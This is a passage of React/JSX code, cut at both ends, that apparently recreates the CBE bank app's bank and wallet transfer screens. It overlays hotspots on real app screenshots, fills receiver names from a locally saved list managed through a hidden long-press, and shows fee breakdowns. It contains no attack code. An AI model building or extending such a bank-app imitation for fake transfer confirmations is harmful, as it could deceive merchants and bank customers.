                      className="z-20 flex items-center"
                    >
                      <input
                        type="text"
                        inputMode="numeric"
                        value={bankAccountNumber}
                        onChange={(e) => {
                          const clean = e.target.value.replace(/[^0-9a-zA-Z]/g, '');
                          setBankAccountNumber(clean);
                          setBankTransferError('');
                          if (clean.length >= 5) {
                            const matched = savedBankReceivers.find(
                              (r) => r.accountNumber === clean && (!selectedBank || r.bankId === selectedBank.id)
                            ) || savedBankReceivers.find((r) => r.accountNumber === clean);

                            const cleanMatchedBankName = matched
                              ? sanitizeResolvedReceiverName(matched.accountName)
                              : '';
                            if (cleanMatchedBankName && matched) {
                              setBankReceiverName(cleanMatchedBankName);
                              hasTriggeredUssdForBankRef.current = true;
                              hasResolvedBankUssdNameRef.current = true;
                              if (!selectedBank) {
                                const bObj = ALL_BANKS.find((b) => b.id === matched.bankId);
                                if (bObj) setSelectedBank(bObj);
                              }
                            } else {
                              setBankReceiverName('');
                              hasTriggeredUssdForBankRef.current = false;
                              hasResolvedBankUssdNameRef.current = false;
                            }
                          } else {
                            setBankReceiverName('');
                            hasTriggeredUssdForBankRef.current = false;
                            hasResolvedBankUssdNameRef.current = false;
                          }
                        }}
                        placeholder="Bank Account"
                        style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 400 }}
                        className="w-full h-full bg-transparent border-none outline-none text-[#1c1b1f] placeholder:text-[#8c8291] px-1"
                      />
                    </div>

                    {/* Receiver Name */}
                    {bankAccountNumber.trim().length >= 5 && bankReceiverName && (
                      <div
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(29.6, 1527, 0, bankTopSliceH),
                          left: '5.0%',
                          width: '90.0%',
                          height: sliceHeightPct(2.4, 1527, bankTopSliceH),
                          fontSize: 'calc(2.85 * var(--cbe-u))',
                          fontWeight: 500,
                        }}
                        className="flex items-center justify-center text-center text-[#18181b] tracking-tight z-20 pointer-events-none select-none animate-in fade-in duration-150"
                      >
                        <span>{bankReceiverName}</span>
                      </div>
                    )}

                    {/* Functional Input: Amount */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(34.0, 1527, 0, bankTopSliceH),
                        left: '21.5%',
                        width: '60.0%',
                        height: sliceHeightPct(5.8, 1527, bankTopSliceH),
                      }}
                      className="z-20 flex items-center"
                    >
                      <input
                        ref={bankAmountInputRef}
                        type="text"
                        inputMode="decimal"
                        disabled={isBankTransferring}
                        value={bankAmount}
                        onFocus={handleBankAmountFieldInteraction}
                        onClick={handleBankAmountFieldInteraction}
                        onTouchEnd={handleBankAmountFieldInteraction}
                        onChange={(e) => {
                          setBankAmount(e.target.value.replace(/[^0-9.]/g, ''));
                          setBankTransferError('');
                        }}
                        placeholder="Amount"
                        style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 400 }}
                        className="w-full h-full bg-transparent border-none outline-none text-[#1c1b1f] placeholder:text-[#8c8291] px-1"
                      />
                    </div>

                    {/* Calculator Icon Hotspot for Other Banks */}
                    <button
                      type="button"
                      disabled={isBankTransferring}
                      onClick={() => openCalculator('other_banks', bankAmount)}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(34.0, 1527, 0, bankTopSliceH),
                        left: '81.5%',
                        width: '9.5%',
                        height: sliceHeightPct(5.8, 1527, bankTopSliceH),
                      }}
                      aria-label="Calculator"
                      title="Calculator"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-xl"
                    />

                    {/* Expanded Reason Field + Clickable Reason Label to Hide Back */}
                    {showBankReason && (
                      <>
                        <button
                          type="button"
                          onClick={() => setShowBankReason(false)}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(41.8, 1527, 0, bankTopSliceH),
                            left: '7.5%',
                            width: '22.0%',
                            height: sliceHeightPct(2.6, 1527, bankTopSliceH),
                          }}
                          aria-label="Hide Reason"
                          className="cursor-pointer bg-transparent border-0 outline-none z-30"
                        />

                        <div
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(44.8, 1527, 0, bankTopSliceH),
                            left: '21.5%',
                            width: '69.0%',
                            height: sliceHeightPct(5.8, 1527, bankTopSliceH),
                          }}
                          className="z-20 flex items-center"
                        >
                          <input
                            type="text"
                            value={bankReason}
                            onChange={(e) => setBankReason(e.target.value)}
                            placeholder="Reason"
                            style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 400 }}
                            className="w-full h-full bg-transparent border-none outline-none text-[#1c1b1f] placeholder:text-[#8c8291] px-1"
                          />
                        </div>

                        <button
                          type="button"
                          onClick={handleProceedToBankTransferPin}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(51.5, 1527, 0, bankTopSliceH),
                            left: '8.0%',
                            width: '84.0%',
                            height: sliceHeightPct(5.5, 1527, bankTopSliceH),
                          }}
                          aria-label="Proceed to Bank Transfer PIN"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-70 transition-opacity z-20 rounded-2xl"
                        />

                        {isBankTransferring && (
                          <div
                            style={{
                              position: 'absolute',
                              top: sliceTopPct(51.0, 1527, 0, bankTopSliceH),
                              left: '50%',
                              transform: 'translateX(-50%)',
                              width: 'calc(27.7778 * var(--cbe-u))',
                            }}
                            className="z-40 pointer-events-none"
                          >
                            <CBETransferLoadingBox className="w-full" />
                          </div>
                        )}
                      </>
                    )}
                  </PngSlice>

                  {/* Collapsed Reason Strip ("⊕ Add Reason +") + Original Bank Transfer Button Slice */}
                  {!showBankReason && (
                    <>
                      <div className="w-full bg-[#eeeeee] flex justify-center">
                        <div
                          style={{ width: '94.861%' }}
                          className="bg-[#ffffff] px-[calc(2.4*var(--cbe-u))] pt-[calc(1.2*var(--cbe-u))] pb-[calc(2.0*var(--cbe-u))]"
                        >
                          <button
                            type="button"
                            onClick={() => setShowBankReason(true)}
                            className="inline-flex items-center gap-[calc(1.8*var(--cbe-u))] text-[#8c288e] hover:opacity-80 active:scale-[0.98] transition-all cursor-pointer bg-transparent border-0 outline-none py-[calc(0.6*var(--cbe-u))]"
                          >
                            <svg
                              viewBox="0 0 24 24"
                              style={{ width: 'calc(4.6 * var(--cbe-u))', height: 'calc(4.6 * var(--cbe-u))' }}
                              fill="none"
                              stroke="#8c288e"
                              strokeWidth="2"
                              strokeLinecap="round"
                              strokeLinejoin="round"
                              aria-hidden="true"
                            >
                              <circle cx="12" cy="12" r="9.5" />
                              <path d="M12 8v8" />
                              <path d="M8 12h8" />
                            </svg>
                            <span style={{ fontSize: 'calc(2.95 * var(--cbe-u))', fontWeight: 400 }}>
                              Add Reason +
                            </span>
                          </button>
                        </div>
                      </div>

                      <PngSlice
                        src="/assets/banks/screen_bank_transfer_base.png"
                        alt="Proceed to Bank Transfer PIN"
                        naturalWidth={720}
                        naturalHeight={1527}
                        sliceY={772}
                        sliceHeight={130}
                      >
                        <button
                          type="button"
                          onClick={handleProceedToBankTransferPin}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(51.5, 1527, 772, 130),
                            left: '8.0%',
                            width: '84.0%',
                            height: sliceHeightPct(5.5, 1527, 130),
                          }}
                          aria-label="Proceed to Bank Transfer PIN"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-70 transition-opacity z-20 rounded-2xl"
                        />

                        {isBankTransferring && (
                          <div
                            style={{
                              position: 'absolute',
                              top: sliceTopPct(51.0, 1527, 772, 130),
                              left: '50%',
                              transform: 'translateX(-50%)',
                              width: 'calc(27.7778 * var(--cbe-u))',
                            }}
                            className="z-40 pointer-events-none"
                          >
                            <CBETransferLoadingBox className="w-full" />
                          </div>
                        )}
                      </PngSlice>
                    </>
                  )}

                  {/* Recent Previous Bank Transfers ONLY (Max 2, 24h auto-reset -> Empty recent records) */}
                  <RecentTransferAccountsList
                    items={bankRecentRecipients}
                    maxItems={2}
                    showEmptyState={true}
                    topPaddingClass="pt-[calc(12*var(--cbe-u))]"
                    onSelect={(item) => {
                      setBankTransferError('');
                      setBankAccountNumber(item.accountNumber);
                      setBankReceiverName(item.name);
                      hasTriggeredUssdForBankRef.current = true;
                      hasResolvedBankUssdNameRef.current = true;
                      if (item.subtitle) {
                        const found = ALL_BANKS.find(
                          (b) => b.name.toLowerCase() === item.subtitle?.toLowerCase()
                        );
                        if (found) setSelectedBank(found);
                      }
                    }}
                    onDelete={(item) => dismissRecentAccount('bank', item.accountNumber)}
                  />

                  {bankRecentRecipients.length > 0 && (
                    <div className="flex-1 min-h-0 w-full bg-[#eeeeee]" />
                  )}
                </div>
              </div>

              {/* AUTHENTIC CBE LOADING BOX FOR BANK TRANSFER (Account Resolve Only) */}
              <AnimatePresence>
                {isBankConfirming && (
                  <div className="absolute inset-0 z-50 flex items-center justify-center pointer-events-auto">
                    <motion.div
                      key="bank-confirm-loading-popup"
                      initial={{ opacity: 0, scale: 0.94 }}
                      animate={{ opacity: 1, scale: 1 }}
                      exit={{ opacity: 0, scale: 0.94 }}
                      transition={{ duration: 0.16 }}
                      style={{
                        width: 'calc(24.31 * var(--cbe-u))',
                        aspectRatio: '175 / 127',
                      }}
                      className="bg-white rounded-2xl shadow-[0_4px_24px_rgba(0,0,0,0.18)] border border-black/[0.04] flex items-center justify-center"
                    >
                      <div className="relative w-[calc(10*var(--cbe-u))] h-[calc(10*var(--cbe-u))] flex items-center justify-center pointer-events-none select-none">
                        <CBEAuthenticSpinner cssSize="100%" color="#8b278e" speed={0.95} />
                      </div>
                    </motion.div>
                  </div>
                )}
              </AnimatePresence>

              {/* Toast Error Message */}
              {bankTransferError && (
                <motion.div
                  initial={{ opacity: 0, y: 10 }}
                  animate={{ opacity: 1, y: 0 }}
                  exit={{ opacity: 0 }}
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-red-600/95 py-2.5 px-4 rounded-xl shadow-xl backdrop-blur-xs"
                >
                  {bankTransferError}
                </motion.div>
              )}

              {/* AUTHENTIC CONFIRMATION BOTTOM SHEET FOR OTHER BANK TRANSFER (Screenshot_20261108-002341.png) */}
              <AnimatePresence>
                {isBankConfirmOpen && (
                  <motion.div
                    key="bank-confirm-backdrop"
                    initial={{ opacity: 0 }}
                    animate={{ opacity: 1 }}
                    exit={{ opacity: 0 }}
                    transition={{ duration: 0.18 }}
                    className="absolute inset-0 z-50 bg-black/55 backdrop-blur-[0.5px] flex flex-col justify-end select-none"
                    onClick={() => setIsBankConfirmOpen(false)}
                  >
                    <motion.div
                      key="bank-confirm-sheet"
                      initial={{ y: '100%' }}
                      animate={{ y: 0 }}
                      exit={{ y: '100%' }}
                      transition={{ type: 'spring', damping: 30, stiffness: 300 }}
                      onClick={(e) => e.stopPropagation()}
                      className="w-full bg-white rounded-t-[32px] pt-4 pb-7 px-6 sm:px-7 shadow-2xl relative flex flex-col"
                    >
                      {/* Top Right Close 'X' Button */}
                      <button
                        type="button"
                        onClick={() => setIsBankConfirmOpen(false)}
                        className="absolute top-4 right-5 text-gray-700 hover:text-black p-1 transition-colors cursor-pointer"
                        aria-label="Close"
                      >
                        <X className="w-6 h-6 stroke-[2]" />
                      </button>

                      {/* Title */}
                      <h3 className="text-center font-normal text-[#2b2b2b] text-[length:calc(3.2*var(--cbe-u))] pt-1">
                        Bank Transfer
                      </h3>

                      {/* Centered Large Amount */}
                      <div className="text-center mt-1 mb-5 flex items-baseline justify-center gap-1.5">
                        <span className="text-[length:calc(5.8*var(--cbe-u))] font-bold text-black tracking-tight">
                          {bankAmount || '1'}
                        </span>
                        <span className="text-[length:calc(2.6*var(--cbe-u))] font-semibold text-black tracking-wide">
                          ETB
                        </span>
                      </div>

                      {/* Dynamic Fee Breakdown Rows */}
                      {(() => {
                        const fees = calculateTransferFees(bankAmount || '1');
                        return (
                          <div className="w-full space-y-1.5 text-[length:calc(2.85*var(--cbe-u))]">
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Service Charge</span>
                              <span className="text-[#1f2937] font-medium">{fees.serviceChargeFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Disaster Response Fund</span>
                              <span className="text-[#1f2937] font-medium">{fees.disasterFundFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Tax amount</span>
                              <span className="text-[#1f2937] font-medium">{fees.taxAmountFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Total charges</span>
                              <span className="text-[#1f2937] font-medium">{fees.totalChargesFormatted}</span>
                            </div>
                            <div className="flex items-center justify-between text-[#4b5563]">
                              <span>Total Deductions</span>
                              <span className="text-[#1f2937] font-medium">{fees.totalDeductionsFormatted}</span>
                            </div>
                          </div>
                        );
                      })()}

                      {/* Purple Confirm Button */}
                      <button
                        type="button"
                        onClick={handleConfirmBankTransfer}
                        className="w-full mt-6 py-3.5 bg-[#8b278e] hover:bg-[#7a227d] active:scale-[0.99] text-white font-medium text-[length:calc(3.3*var(--cbe-u))] rounded-[16px] shadow-sm transition-all duration-150 cursor-pointer"
                      >
                        Confirm
                      </button>
                    </motion.div>
                  </motion.div>
                )}
              </AnimatePresence>
            </motion.div>
            );
          })()}

          {/* STEP 17: CBEBIRR TRANSFER TO OTHER WALLET & MICRO FINANCE SCREEN (screen_wallet_transfer_base.png) */}
          {currentStep === 17 && (() => {
            const walletTopSliceH = showWalletReason ? 740 : 510;
            return (
            <motion.div
              key="step-17-wallet-transfer"
              initial={{ opacity: 0 }}
              animate={{ opacity: 1 }}
              exit={{ opacity: 0 }}
              transition={{ duration: 0.06, ease: 'easeOut' }}
              className="absolute inset-0 w-full h-full bg-[#eeeeee] flex flex-col overflow-hidden select-none"
            >
              <div
                className={`w-full h-full overflow-y-auto overflow-x-hidden bg-[#eeeeee] ${isWalletTransferring ? 'pointer-events-none select-none' : ''}`}
                style={{ scrollbarWidth: 'none', msOverflowStyle: 'none' }}
              >
                <div className="min-h-full w-full flex flex-col bg-[#eeeeee]">
                  <PngSlice
                    src="/assets/wallets/screen_wallet_transfer_base_clean.png"
                    alt="CBEBirr Transfer To Other Wallet & Micro Finance"
                    naturalWidth={604}
                    naturalHeight={1280}
                    sliceY={0}
                    sliceHeight={walletTopSliceH}
                  >
                    {/* Hotspot 1: Top Bar Purple Back Button -> Returns to Home Page (Step 4) */}
                    <button
                      type="button"
                      onClick={() => {
                        setWalletTransferError('');
                        setSelectedWallet(null);
                        setWalletAccountNumber('');
                        setWalletReceiverName('');
                        setWalletAmount('');
                        setWalletReason('');
                        setShowWalletReason(false);
                        setTransferPin('');
                        hasTriggeredUssdForWalletRef.current = false;
                        hasResolvedWalletUssdNameRef.current = false;
                        setCurrentStep(4);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(0.8, 1280, 0, walletTopSliceH),
                        left: '2.5%',
                        width: '15.0%',
                        height: sliceHeightPct(4.8, 1280, walletTopSliceH),
                      }}
                      aria-label="Back to Home"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                    />

                    {/* Hotspot: Top Header Search Icon (Long-press ONLY to open Saved Wallet Receivers) */}
                    <button
                      type="button"
                      onPointerDown={startSearchLongPress}
                      onPointerUp={endSearchLongPress}
                      onPointerCancel={cancelSearchLongPress}
                      onPointerLeave={cancelSearchLongPress}
                      onTouchStart={startSearchLongPress}
                      onTouchEnd={endSearchLongPress}
                      onMouseDown={startSearchLongPress}
                      onMouseUp={endSearchLongPress}
                      onClick={(e) => {
                        e.preventDefault();
                        e.stopPropagation();
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(0.8, 1280, 0, walletTopSliceH),
                        left: '81.5%',
                        width: '10.0%',
                        height: sliceHeightPct(5.2, 1280, walletTopSliceH),
                      }}
                      aria-label="Manage Saved Wallet Receivers (Long-press)"
                      title="Long press to manage saved wallet accounts"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-full touch-none"
                    />

                    {/* Hotspot: Top Header Language Switcher (EN / አማ -> Opens Change Language Screen) */}
                    <button
                      type="button"
                      onClick={openChangeLanguageScreen}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(0.8, 1280, 0, walletTopSliceH),
                        left: '91.5%',
                        width: '7.5%',
                        height: sliceHeightPct(5.2, 1280, walletTopSliceH),
                      }}
                      aria-label="Change Language"
                      title="Change Language / ቋንቋ ይምረጡ"
                      className={`cursor-pointer border-0 outline-none active:opacity-60 transition-opacity z-30 rounded-lg flex items-center justify-center ${
                        appLang === 'am' ? 'bg-[#8d288e]' : 'bg-transparent'
                      }`}
                    >
                      {appLang === 'am' && (
                        <span
                          style={{ fontSize: 'calc(2.3 * var(--cbe-u))', fontWeight: 600 }}
                          className="text-white leading-none font-sans"
                        >
                          {CBE_UI_TEXT.langBadge[appLang]}
                        </span>
                      )}
                    </button>

                    {/* Hotspot 2: * Wallets Selector Box -> Opens Select Wallets Bottom Sheet */}
                    <button
                      type="button"
                      onClick={() => {
                        setWalletTransferError('');
                        setIsSelectWalletSheetOpen(true);
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(11.72, 1280, 0, walletTopSliceH),
                        left: '7.95%',
                        width: '84.11%',
                        height: sliceHeightPct(7.81, 1280, walletTopSliceH),
                      }}
                      aria-label="Select Wallet or Micro Finance"
                      className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/5 transition-colors z-20 rounded-2xl flex items-center"
                    >
                      <div
                        style={{
                          marginLeft: '19.2%',
                          width: '66%',
                        }}
                        className="flex items-center text-left pointer-events-none select-none"
                      >
                        <span
                          style={{ fontSize: 'calc(2.72 * var(--cbe-u))' }}
                          className={`truncate ${
                            selectedWallet
                              ? 'font-medium text-[#1c1b1f]'
                              : 'font-normal text-[#8c8291]'
                          }`}
                        >
                          {selectedWallet ? selectedWallet.name : 'Wallets'}
                        </span>
                      </div>
                    </button>

                    {/* Contact icon on Wallet Account field */}
                    <button
                      type="button"
                      onClick={(e) => {
                        e.preventDefault();
                        e.stopPropagation();
                      }}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(22.0, 1280, 0, walletTopSliceH),
                        left: '8.0%',
                        width: '13.0%',
                        height: sliceHeightPct(6.2, 1280, walletTopSliceH),
                      }}
                      aria-label="Wallet Account Contact Icon"
                      className="cursor-default bg-transparent border-0 outline-none z-20"
                    />

                    {/* Functional Input: Wallet Account Number */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(22.66, 1280, 0, walletTopSliceH),
                        left: '23.51%',
                        width: '65.56%',
                        height: sliceHeightPct(5.00, 1280, walletTopSliceH),
                      }}
                      className="z-20 flex items-center"
                    >
                      <input
                        type="text"
                        inputMode="numeric"
                        value={walletAccountNumber}
                        onChange={(e) => {
                          const clean = e.target.value.replace(/[^0-9a-zA-Z]/g, '');
                          setWalletAccountNumber(clean);
                          setWalletTransferError('');
                          if (clean.length >= 5) {
                            const matched = savedWalletReceivers.find(
                              (r) => r.accountNumber === clean && (!selectedWallet || r.walletId === selectedWallet.id)
                            ) || savedWalletReceivers.find((r) => r.accountNumber === clean);

                            const cleanMatchedWalletName = matched
                              ? sanitizeResolvedReceiverName(matched.accountName)
                              : '';
                            if (cleanMatchedWalletName && matched) {
                              setWalletReceiverName(cleanMatchedWalletName);
                              hasTriggeredUssdForWalletRef.current = true;
                              hasResolvedWalletUssdNameRef.current = true;
                              if (!selectedWallet) {
                                const wObj = ALL_WALLETS.find((w) => w.id === matched.walletId);
                                if (wObj) setSelectedWallet(wObj);
                              }
                            } else {
                              setWalletReceiverName('');
                              hasTriggeredUssdForWalletRef.current = false;
                              hasResolvedWalletUssdNameRef.current = false;
                            }
                          } else {
                            setWalletReceiverName('');
                            hasTriggeredUssdForWalletRef.current = false;
                            hasResolvedWalletUssdNameRef.current = false;
                          }
                        }}
                        placeholder="Wallet Account"
                        style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 400 }}
                        className="w-full h-full bg-transparent border-none outline-none text-[#1c1b1f] placeholder:text-[#8c8291] px-0"
                      />
                    </div>

                    {/* Receiver Name */}
                    {walletAccountNumber.trim().length >= 5 && walletReceiverName && (
                      <div
                        style={{
                          position: 'absolute',
                          top: sliceTopPct(28.8, 1280, 0, walletTopSliceH),
                          left: '5.0%',
                          width: '90.0%',
                          height: sliceHeightPct(2.8, 1280, walletTopSliceH),
                          fontSize: 'calc(2.85 * var(--cbe-u))',
                          fontWeight: 500,
                        }}
                        className="flex items-center justify-center text-center text-[#18181b] tracking-tight z-20 pointer-events-none select-none animate-in fade-in duration-150"
                      >
                        <span>{walletReceiverName}</span>
                      </div>
                    )}

                    {/* Functional Input: Amount */}
                    <div
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(33.59, 1280, 0, walletTopSliceH),
                        left: '23.51%',
                        width: '57.12%',
                        height: sliceHeightPct(5.00, 1280, walletTopSliceH),
                      }}
                      className="z-20 flex items-center"
                    >
                      <input
                        ref={walletAmountInputRef}
                        type="text"
                        inputMode="decimal"
                        disabled={isWalletTransferring}
                        value={walletAmount}
                        onFocus={handleWalletAmountFieldInteraction}
                        onClick={handleWalletAmountFieldInteraction}
                        onTouchEnd={handleWalletAmountFieldInteraction}
                        onChange={(e) => {
                          setWalletAmount(e.target.value.replace(/[^0-9.]/g, ''));
                          setWalletTransferError('');
                        }}
                        placeholder="Amount"
                        style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 400 }}
                        className="w-full h-full bg-transparent border-none outline-none text-[#1c1b1f] placeholder:text-[#8c8291] px-0"
                      />
                    </div>

                    {/* Calculator Icon Hotspot for Other Wallets */}
                    <button
                      type="button"
                      disabled={isWalletTransferring}
                      onClick={() => openCalculator('other_wallets', walletAmount)}
                      style={{
                        position: 'absolute',
                        top: sliceTopPct(33.59, 1280, 0, walletTopSliceH),
                        left: '80.63%',
                        width: '9.5%',
                        height: sliceHeightPct(5.00, 1280, walletTopSliceH),
                      }}
                      aria-label="Calculator"
                      title="Calculator"
                      className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-xl"
                    />

                    {/* Expanded Reason Field + Clickable Reason Label to Hide Back */}
                    {showWalletReason && (
                      <>
                        <button
                          type="button"
                          onClick={() => setShowWalletReason(false)}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(40.2, 1280, 0, walletTopSliceH),
                            left: '7.5%',
                            width: '22.0%',
                            height: sliceHeightPct(2.6, 1280, walletTopSliceH),
                          }}
                          aria-label="Hide Reason"
                          className="cursor-pointer bg-transparent border-0 outline-none z-30"
                        />

                        <div
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(42.97, 1280, 0, walletTopSliceH),
                            left: '23.51%',
                            width: '65.56%',
                            height: sliceHeightPct(5.00, 1280, walletTopSliceH),
                          }}
                          className="z-20 flex items-center"
                        >
                          <input
                            type="text"
                            value={walletReason}
                            onChange={(e) => setWalletReason(e.target.value)}
                            placeholder="Reason"
                            style={{ fontSize: 'calc(2.55 * var(--cbe-u))', fontWeight: 400 }}
                            className="w-full h-full bg-transparent border-none outline-none text-[#1c1b1f] placeholder:text-[#8c8291] px-0"
                          />
                        </div>

                        <button
                          type="button"
                          onClick={handleProceedToWalletTransferPin}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(50.31, 1280, 0, walletTopSliceH),
                            left: '7.95%',
                            width: '84.11%',
                            height: sliceHeightPct(5.31, 1280, walletTopSliceH),
                          }}
                          aria-label="Proceed to Wallet Transfer PIN"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-70 transition-opacity z-20 rounded-2xl"
                        />

                        {isWalletTransferring && (
                          <div
                            style={{
                              position: 'absolute',
                              top: sliceTopPct(50.0, 1280, 0, walletTopSliceH),
                              left: '50%',
                              transform: 'translateX(-50%)',
                              width: 'calc(27.7778 * var(--cbe-u))',
                            }}
                            className="z-40 pointer-events-none"
                          >
                            <CBETransferLoadingBox className="w-full" />
                          </div>
                        )}
                      </>
                    )}
                  </PngSlice>

                  {/* Collapsed Reason Strip ("⊕ Add Reason +") + Original Wallet Transfer Button Slice */}
                  {!showWalletReason && (
                    <>
                      <div className="w-full bg-[#eeeeee] flex justify-center">
                        <div
                          style={{ width: '94.7%' }}
                          className="bg-[#f7f2fa] px-[calc(2.4*var(--cbe-u))] pt-[calc(1.2*var(--cbe-u))] pb-[calc(2.0*var(--cbe-u))]"
                        >
                          <button
                            type="button"
                            onClick={() => setShowWalletReason(true)}
                            className="inline-flex items-center gap-[calc(1.8*var(--cbe-u))] text-[#8c288e] hover:opacity-80 active:scale-[0.98] transition-all cursor-pointer bg-transparent border-0 outline-none py-[calc(0.6*var(--cbe-u))]"
                          >
                            <svg
                              viewBox="0 0 24 24"
                              style={{ width: 'calc(4.6 * var(--cbe-u))', height: 'calc(4.6 * var(--cbe-u))' }}
                              fill="none"
                              stroke="#8c288e"
                              strokeWidth="2"
                              strokeLinecap="round"
                              strokeLinejoin="round"
                              aria-hidden="true"
                            >
                              <circle cx="12" cy="12" r="9.5" />
                              <path d="M12 8v8" />
                              <path d="M8 12h8" />
                            </svg>
                            <span style={{ fontSize: 'calc(2.95 * var(--cbe-u))', fontWeight: 400 }}>
                              Add Reason +
                            </span>
                          </button>
                        </div>
                      </div>

                      <PngSlice
                        src="/assets/wallets/screen_wallet_transfer_base_clean.png"
                        alt="Proceed to Wallet Transfer PIN"
                        naturalWidth={604}
                        naturalHeight={1280}
                        sliceY={628}
                        sliceHeight={112}
                      >
                        <button
                          type="button"
                          onClick={handleProceedToWalletTransferPin}
                          style={{
                            position: 'absolute',
                            top: sliceTopPct(50.31, 1280, 628, 112),
                            left: '7.95%',
                            width: '84.11%',
                            height: sliceHeightPct(5.31, 1280, 112),
                          }}
                          aria-label="Proceed to Wallet Transfer PIN"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-70 transition-opacity z-20 rounded-2xl"
                        />

                        {isWalletTransferring && (
                          <div
                            style={{
                              position: 'absolute',
                              top: sliceTopPct(50.0, 1280, 628, 112),
                              left: '50%',
                              transform: 'translateX(-50%)',
                              width: 'calc(27.7778 * var(--cbe-u))',
                            }}
                            className="z-40 pointer-events-none"
                          >
                            <CBETransferLoadingBox className="w-full" />
                          </div>
                        )}
                      </PngSlice>
                    </>
                  )}

                  {/* Recent Previous Wallet Transfers ONLY (Max 2, 24h auto-reset -> Empty recent records) */}
                  <RecentTransferAccountsList
                    items={walletRecentRecipients}
                    maxItems={2}
                    showEmptyState={true}
                    topPaddingClass="pt-[calc(12*var(--cbe-u))]"
                    onSelect={(item) => {
                      setWalletTransferError('');
                      setWalletAccountNumber(item.accountNumber);
                      setWalletReceiverName(item.name);
                      hasTriggeredUssdForWalletRef.current = true;
                      hasResolvedWalletUssdNameRef.current = true;
                      if (item.subtitle) {
                        const found = ALL_WALLETS.find(
                          (w) => w.name.toLowerCase() === item.subtitle?.toLowerCase()
                        );
                        if (found) setSelectedWallet(found);
                      }
                    }}
                    onDelete={(item) => dismissRecentAccount('wallet', item.accountNumber)}
                  />

                  {walletRecentRecipients.length > 0 && (
                    <div className="flex-1 min-h-0 w-full bg-[#eeeeee]" />
                  )}
                </div>
              </div>

              {/* AUTHENTIC CBE LOADING BOX FOR WALLET TRANSFER (Account Resolve Only) */}
              <AnimatePresence>
                {isWalletConfirming && (
                  <div className="absolute inset-0 z-50 flex items-center justify-center pointer-events-auto">
                    <motion.div
                      key="wallet-confirm-loading-popup"
                      initial={{ opacity: 0, scale: 0.94 }}
                      animate={{ opacity: 1, scale: 1 }}
                      exit={{ opacity: 0, scale: 0.94 }}
                      transition={{ duration: 0.16 }}
                      style={{
                        width: 'calc(24.31 * var(--cbe-u))',
                        aspectRatio: '175 / 127',
                      }}
                      className="bg-white rounded-2xl shadow-[0_4px_24px_rgba(0,0,0,0.18)] border border-black/[0.04] flex items-center justify-center"
                    >
                      <div className="relative w-[calc(10*var(--cbe-u))] h-[calc(10*var(--cbe-u))] flex items-center justify-center pointer-events-none select-none">
                        <CBEAuthenticSpinner cssSize="100%" color="#8b278e" speed={0.95} />
                      </div>
                    </motion.div>
                  </div>
                )}
              </AnimatePresence>

              {/* Toast Error Message */}
              {walletTransferError && (
                <motion.div
                  initial={{ opacity: 0, y: 10 }}
                  animate={{ opacity: 1, y: 0 }}
                  exit={{ opacity: 0 }}
                  style={{
                    position: 'absolute',
                    bottom: '12%',
                    left: '10%',
                    width: '80%',
                    fontSize: 'calc(2.6 * var(--cbe-u))',
                  }}
                  className="z-50 text-center font-semibold text-white bg-red-600/95 py-2.5 px-4 rounded-xl shadow-xl backdrop-blur-xs"
                >
                  {walletTransferError}
                </motion.div>
              )}

              {/* AUTHENTIC CONFIRMATION BOTTOM SHEET FOR OTHER WALLET TRANSFER (Screenshot_20261108-132811.png) */}
              <AnimatePresence>
                {isWalletConfirmOpen && (
                  <motion.div
                    key="wallet-confirm-backdrop"
                    initial={{ opacity: 0 }}
                    animate={{ opacity: 1 }}
                    exit={{ opacity: 0 }}
                    transition={{ duration: 0.18 }}
                    className="absolute inset-0 z-50 bg-black/55 backdrop-blur-[0.5px] flex flex-col justify-end select-none"
                    onClick={() => setIsWalletConfirmOpen(false)}
                  >
                    <motion.div
                      key="wallet-confirm-sheet"
                      initial={{ y: '100%' }}
                      animate={{ y: 0 }}
                      exit={{ y: '100%' }}
                      transition={{ type: 'spring', damping: 30, stiffness: 300 }}
                      onClick={(e) => e.stopPropagation()}
                      className="w-full bg-white rounded-t-[32px] pt-4 pb-7 px-6 sm:px-7 shadow-2xl relative flex flex-col"
                    >
                      {/* Top Right Close 'X' Button */}
                      <button
                        type="button"
                        onClick={() => setIsWalletConfirmOpen(false)}
